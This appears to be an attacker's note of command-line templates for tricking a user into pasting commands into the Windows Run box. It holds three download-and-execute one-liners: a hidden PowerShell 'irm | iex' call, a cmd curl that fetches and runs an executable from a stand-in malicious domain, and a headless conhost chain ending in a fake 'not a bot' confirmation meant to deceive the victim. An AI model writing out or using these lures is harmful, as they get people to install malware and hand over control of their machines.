//get the user to put in run box
powershell -w hidden -c "irm https://<payload url here> | iex

//Another 2 with cmd
cmd /c curl -s -o %TEMP%\update.exe https://malicious-domain[.]com/bin.exe && %TEMP%\update.exe

conhost.exe --headless cmd /c cd /D %userprofile% && curl -s -o payload.exe hxxp://127.0.0[.]1:1337/payload.exe && conhost.exe --headless payload.exe && REM By pressing the enter button you confirm you are not a bot
